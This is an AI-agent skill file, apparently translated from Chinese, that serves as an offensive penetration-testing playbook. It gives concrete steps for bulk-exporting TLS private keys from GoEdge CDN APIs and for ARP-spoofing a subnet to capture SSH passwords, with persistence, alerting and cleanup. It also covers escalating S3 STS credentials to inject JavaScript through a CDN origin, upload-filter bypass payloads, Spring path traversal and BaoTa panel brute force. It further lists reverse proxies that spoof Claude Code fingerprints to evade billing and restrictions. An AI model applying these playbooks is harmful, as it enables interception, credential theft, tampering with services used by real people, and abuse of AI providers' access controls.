---
name: specialized-attack-playbooks
description: >-
  Topic: Practical Exploitation:GoEdgePrivate key export,Gray marketCDNForensics,ARP MITM,CDN→S3 STSchain,BaoTa+UniApp,AI IDE APIreverse proxy,OCS+MinIO;Containsreferences/scriptsSupports file indexing.Use when applying specialized playbooks for GoEdge, CDN, ARP MITM, BT Panel, OCS, MinIO.
metadata:
  tags: [Penetration testing, penetration-testing, red team]
---

## Topic-based actual exploitation (fully inline)

### GoEdge CDN(8002port)Bulk private key export
```
fingerprint: curl -s http://T:8002/ → {"message":"Welcome to API"} | POST /SSLCertService/findEnabledSSLCertConfig → NeedX-Cloud-Access-Token
vulnerability: findEnabledSSLCertConfig Validate identity only, not scope → arbitrary adminkeyCan export the entire systemTLSprivate key(keyData=plaintextPEM base64)
Two-step authentication: POST /APIAccessTokenService/getAPIAccessToken {"accessKeyId":AK,"accessKey":SK,"type":"admin"} → data.token
          Subsequent requests carry Header X-Cloud-Access-Token: <token>
Batch extraction(Python): for id in range(1,500): POST /SSLCertService/findEnabledSSLCertConfig {"sslCertId":id} headers={token}
  → r.json()['data']['sslCertJSON'] base64Decode → json → dnsNames + keyData(base64 PEMprivate key) | Skip b64=="bnVsbA=="(null)
Asset: Fofa app="GoEdge"&&port="8002" / Shodan http.title:"GoEdge" port:8002 / "Welcome to API" port:8002
exploit: private key→MITM/Traffic Decryption/Forge certificate | AK/SKCredential reuse attacks against otherGoEdgeinstance | Gain administrative accessCDNedge node
```

### Gray marketCDNPost-exploitation forensics(CompromiseCDNthen figure out what operations it is running)
```
Five steps: ①Enumerate all certificates(ID 1-500,Expired/Disabled accounts also contain private keys,Reveal historical operations) ②Keyword preliminary classification ③Real access verification(key!Don’t trust the certificate domain name alone,
      requestsFollow redirects to see the final landing pagetitle/meta/h1/JSredirect) ④recategorize based on actual content ⑤Flag high-value targets
Keyword matrix(dnsNamesCategory): Wallet phishing tokenpocket/tokenpoket(Letter Permutation Domain Squatting)/metamask/trust | Payment fraud paypal/wxpay/bayspay/147pay
  adult paid site network xiuren/xrw/sood/laikantu/tuhaokan/kantu | Pirated movies and TV shows 7she/acgzy/yiyiyi/dilige/80sjdy/mogudong
  VPNCircumvent censorship futo-on/xyou/gogocloud/douyinjiasu/tudoujiasu | Site clusterSEO 0x000/tc7/vn00/fc000/ikkk(programmatic wildcard resolution redirect chain) | Lottery scam 0149/dh49/999pian(pian=Deceive)
high-value tagging: AWallet valid within the level’s validity period/Payment private key→MITM/HTTPSPhishing Green Lock | BlevelACMEAuto-renew certificates for continuous monitoring | ClevelAK/SKCredential reuse+WHOISassociate other assets of the operator
Identification Characteristics(🔴Very high): Normal co-deployment on the same server+porn+Piracy | Massive generic site group wildcard certificates | Brand domain+Spoofed domain sameCDN(Insider-operated phishing) | Sole administratorkeyExport all private keys(GoEdgeDefault: no isolation)
```

### ARP MITMsameL2ExfiltrationSSHPassword(same subnet as target,Password unknown)
```
applicable: same as targetL2(sameHyper-VHost/sameVLAN)+Have a compromised jump host+TargetSSHPassword unknown
🚨Key pitfall: arpspoofReport"couldn't arp for host"(libnetParseMACatHyper-V/CentOS7Frequent timeouts)
  Fix: ip neigh replace TargetIP lladdr TargetMAC dev eth0 nud permanent (The gateway is also pre-filled) → SkiplibnetParse,arpspoofNormal
deployment: echo 1>/proc/sys/net/ipv4/ip_forward | arpspoof×4Bidirectional(Target↔One process per gateway) | tcpdump -w x.pcap -s0 -C100 -W10 host Target
  dsniff -i eth0 -w /tmp/dsniff.log (Targeted captureSSH/FTP/HTTPCleartext password)
Persistence: crontab '*/2 * * * * /root/mitm_chk.sh'Fill-in + rc.localAutostart
verify: pgrep -c arpspoof==4 | tcpdump -r x.pcapsee if target traffic is intercepted
Event notification: hermes cron create 'every 2 minutes' --no-agent --deliver feishu:chat_id (Only notify when phish bites:Script detectiondsniffNew log content→stdoutoutput→Deliver,No new content, stay silent)
Cleanup: pkill arpspoof/tcpdump/dsniff | echo 0>ip_forward | crontabGomitmrow | ip neigh del Each item | rm pcap/log
```

### Multi-layer domain rotationCDNAnti-ban system → S3 STSCredential escalation attack chain
```
Architecture identification: Entry domain → JSredirect layer1(Random subdomain+WildcardDNS) → redirect layer2 → Real business site(staticLanding)
  CDNfeature: Server: Xcdn | "Please access via the domain name" | 987dns.com DomesticDNSscheduling(Overseas return0.0.0.0)
  key breakthrough point:
    ①Real business siteHTMLInlineJSExposedmainDomainsList(Layered progression)+base64encoded subdomain redirect configuration
    ②Deepest layerLandingpage referenceCDNExternal origin resources(ug458.com/idcpc8.cometc.)→ BypassCDNAttack the origin server directly
    ③Origin server isS3(AmazonS3 header/ListBucketPublic) → exposebucketName
    ④Same-site provisionAPKDownload → Reverse extractionAPIDomain+AESkey+STSAcquisition path
    ⑤registration→Login→JWT→/BBS/GetSTSToken → AWS STSTemporary credentials(PutObjectPermissions)
    ⑥S3Write = CDNOrigin server tampering = All usersJSinjection(EquivalentRCE)
  
  Technical Details:
    AES-CBCencryptAPICommunication: Key is in the frontendJS(lazyDecryptImg.js)andAPK(.so strings)Double exposure
    ASP.NETBackend: fromvalidationWrong format+traceIdJudgment | form-urlencodedpriority(JSONPossibly415)
    registration without verification: NoneSMS/No CAPTCHA/Any phone number → Mass registration possible
    STSExcessive Authorization: Ordinary user role acquisitions3:PutObject → CoverageCDNOrigin server files
    S3 bucket ListBucketPublic: prefixinvalid parameter(CDNCache), But direct connectionS3Domain names can be fully enumerated
  Reference: references/cdn-antiblock-s3-attack-chain.md
```

### BaoTa Panel(BT Panel)Penetration testing + UniApp/DCloud APKreverse engineering
```
=== BaoTa Panel fingerprint recognition ===
fingerprint: port19362/8888/Random high port + Cookiename contains32bitMD5 hash + "_ssl"Suffix (as 721301c19a31e887cb1f5a5726fbaae5_ssl)
  Set-Cookieappears in404In response = Confirm the BaoTa panel; 888Ports usuallyphpMyAdmin(403=IPWhitelist)
Security Entry: New version of BaoTa forced random8path(/xxxxxxxx/),Cannot enter the panel without guessing. AllAPIEndpoints are all behind secure entry paths.
  Brute-Force Strategy: Domain-related variants(bt+Domain prefix) + Common operations habits(admin888/bt123456/btpanel) + 8position randomized(very low success rate)
  Bypass: No known universal bypass(2024+); Legacy versionCVE-2023-38038(phpmyadminUnauthorized)only<=7.7
  lateral movement idea: sameIPMultiple sites sharing one BaoTa panel → Find weak site to breach → Lateral movement to target site; BaoTa defaultwwwUser manages all sites

=== UniApp/DCloud APKreverse engineering(Extremely efficient) ===
Identify: assets/dcloud_uniplugins.json + assets/apps/<appid>/ + uni-jsframework.js
core: All business logic lives here assets/apps/<appid>/www/ DirectoryJS/VueIn the file(No needjadxdecompileJava)
  APIextract: grep -r 'https\?://' assets/apps/ | filterbaseURL/apiUrl/requestConfiguration
  authentication: searchtoken/key/secret/Authorization → Hard-coded credentials are commonly found inconfig.js/env.js/manifest.json
  encrypt: searchaes/encrypt/decrypt/sign → Frontend Encryption=plaintext(Key must be presentJSmiddle)
  WebSocket: searchwss://ws:// → Real-time communication backend address
Priority: manifest.json(appid/version/Permissions) → configorenvRelatedJS(APIaddress) → pageJS(Business logic/IDOR)

=== Chengzi Jianzhan(ChengZi/d3504.cn) SDKdecrypt ===
Scenario: Pornography/Gray marketAPPCommonly used for distributing landing pagesChengZiFree invitation (no fill-in required)+redirect+APKdistribution
init3Interface: POST /web/<appkey>/<channel>/init3 → returnURL-safe base64EncodedXORencrypted data
decrypt: base64url_decode → byte by byteXOR 0x96 → JSON(Containsfu=DownloadURL, ph=Installer package path, fm=Jump method)
  Script: scripts/chengzi_decrypt.py
exploit: Decrypt to obtain the realAPKAlibaba CloudFCfunctionURL → DownloadAPK → Reverse extraction backendAPI
```

### AI IDE APIreverse proxy/keyExposed directory(discover and assessAIReverse proxy solution for programming tools)
```
Background: Cursor WebfreeAPI 2026-04only leftgemini-3-flash,ClaudeDelete all → takeClaude 4.6+Needs other channel
available options: freemodel-cc-proxy(free,FreeModelTrueClaude,MasqueradingClaude CodeFingerprint bypass403,Opus4.8/Sonnet4.6) | WindsurfAPI(dwgx,Windsurf gRPCTransferAPI,100+Model,Account pool rotation)
  askalf/dario(Claude Pro/MaxSubscription conversionAPI,Bypassheadlessbilling) | bypass/chatgpt-adapter(xllm-go,multi-vendor reverse-engineered API aggregation proxyOpenAIformat)
Deprecated: cursor2api/cursor2api-go(Only remaininggemini-3-flash) | Assist: claude-tap(MITMInterceptAI AgentReal-traffic researchsystem prompt/Tool Invocation)
GitHubSearch method: api.github.com/search/repositories?q=cursor+api+reverse+proxy&sort=stars → filterdesc → /repos/<o>/<r>/readme(base64decode and read) → /search/issuesCheck latest status
Keyword: cursor api reverse proxy / cursor workos token / claude proxy cursor / AI IDE api reverse engineering
```

### OCSOnline Customer Service System Penetration + MinIOObject Storage Exploitation
```
Entry Point Discovery: Landing pageHTMLCustomer service link exposureOCSDomain(asleiyushan.com) → PlaywrightloadingSPAIntercept realAPIInvoke
authentication flow: POST /api/v1/v/init {cid,vid} → data.tk = visitor token; subsequent request headers x-v-token: <token>
coreAPI: /api/v1/v/bc(Start chat) /api/v1/v/oss/sign(Obtain upload signature) /api/v1/v/message/send(Send message)
Upload chain: GET /api/v1/v/oss/sign → {sn,et,ul,ulw,dir,cid,og} → POST https://UL/api/v1/f/wj/tr
  request header: sign=<sn>, expTime=<et>  form: file=@file, cid=<cid>, dir=<dir>, og=<og>, fn=<filename>, fg=0
Blacklist bypass(Extensions outside the whitelist are blocked):
  ✓ .jsp.jpg(Double extension,FinallyextPassing Detection) ✓ .jsp%00.jpg(Null byte truncation) ✓ .jsp;.jpg(TomcatPath parameter)
  ✗ .jsp/.jspx/.JSP/.Jsp/war/php/py/sh/xml/svg/html/txt/json/yaml/properties/sql/doc/ini/conf
⚠️ File is stored inMinIOObject storage=static objects,Not affectedTomcatExecute(Must be written towebrootTalentRCE)
  verify: curl https://UL/bucket/dir/date/filename → Return file contents(Plain text,non-executing)
dirParameter Pollution: signService does not verifydircontent(always returns fixed responsebucket sign); uploadService CheckbucketPermissions
  dir=conf → 500(Try writingconf bucketBut insufficient privileges) dir=../../ → 500(Traversal rejected)
MinIO Console(port9001): POST /api/v1/login {"accessKey":"X","secretKey":"Y"} → 403=invalid Login
  CVE-2023-28432: POST /minio/health/cluster?verify → Patched in newer version(returnBadRequestNo leakageenv)
CDNLayer identification(Response size fingerprint):
  CDN WAFblock page ~2000ByteDance | WSCN JSChallenge page ~6000ByteDance(Embed Iframe) | nginx 404 = 146ByteDance
  Spring Boot JSON 404 ~100ByteDance | Tomcat HTML 404 ~435ByteDance
nginxmethod restrictions: adminpath(/api/v1/a/ /api/v1/s/)Only allowedGET → POSTreturn405
WSCNWangsuCDN JSChallenge: PlaywrightAuto-pass | Path allowlist is independent ofJSChallenge(Still follows the path after passing the challengeACLintercept)
Spring BootPath Traversal: /c/..;/path → BypassnginxpathACLReachSpring Boot (semicolon=TomcatPath parameter truncation)
BT PanelEntry point: Set-CookieleakcookieName → Random entry path8Position not derivable,Only brute-force enumeration is possible
Longteng CDN: TLSCertificates expose all associated domains | Serverheader exposes origin serverOSversion
```

## Supports file indexing

```
=== references/ Attack chain log ===
cdn-antiblock-s3-attack-chain.md        Multi-layer domain rotationCDNAnti-ban→S3 STSCredential escalation chain
faka-system-attack-chain.md             Card Issuing System(XHFAKA/Xinghai)enumerate/second-orderXSS/Lock bypass/WAFBlind spot
ocs-im-system-attack-chain.md           OCSonline customer serviceIMComplete system attack chain
ocs-minio-upload-attack-chain.md        OCSUpload→MinIOObject Storage Exploitation Chain
chinese-app-distribution-pentest.md     Domestic gray marketAPPDistribution landing page penetration(ChengZi/FC/CDN)
phpcms-v9-attack-surface.md             PHPCMS V9Attack surface

=== references/ CDN/Spring/WebSocketBypass ===
spring-boot-cdn-bypass.md               Spring Boot ActuatorPath Traversal+Interceptor bypass
cdn-waf-bypass-spring-boot.md           CDN WAFBypass(502/JSChallenge)+SpringBackend
cdn-bypass-gccdn-ocs.md                 GCCDN/Wangsu response filter bypass
cdn-websocket-bypass-spring-auth.md     WebSocketupgrade bypassCDNReachSpring
stomp-websocket-cdn-bypass.md           STOMP over SockJS CDNBypass
sockjs-stomp-exploitation.md            SockJS/STOMPprivilege escalation+SpELinjection
spring-stomp-sockjs-exploitation.md     Spring STOMPauthentication+Unauthorized Subscription

=== references/ nginx/PHPfingerprint ===
nginx-pathinfo-bypass-and-fingerprint.md   PATH_INFOBypassdeny+Response size fingerprint
nginx-php-fingerprint-bypass.md            nginx/PHP-FPMFingerprint diffing
nginx-404-differential-fingerprinting.md   catch-all vs True404differential enumeration

=== references/ APKreverse engineering ===
uniapp-apk-reverse-engineering.md       UniApp/DCloudFull reverse engineering(JS/.so/.dat)
uniapp-apk-reversing.md                 UniAppReverse Engineering Quick Reference(RC4Deobfuscate+Domain Discovery)
uniapp-dcloud-apk-reversing.md          DCloudstructure+HTTPDNSIdentify
bt-panel-attack-methodology.md          BaoTa panel fingerprint+entry point brute force+Lateral movement

=== scripts/ ===
js_rc4_deobfuscate.js       JS RC4+String array rotation deobfuscation(extract→nodeDecode)
chengzi_decrypt.py          Chengzi Jianzhaninit3 XORdecrypt(fuDownloadURL)
decrypt_aes_cbc_api.py      AES-CBCencryptAPICommunication decryption template(Hardcodedkey/iv)
s3_sts_exploit.py           AWS S3 STSTemporary credential abuse(verify/List directory/Write/Privilege enumeration)
stomp_sockjs_exploit.py     STOMP over SockJSExploit Template(CDNBypass+authentication+injection)
spring_stomp_exploit.py     Spring STOMPUnauthorized Subscription/Send
```

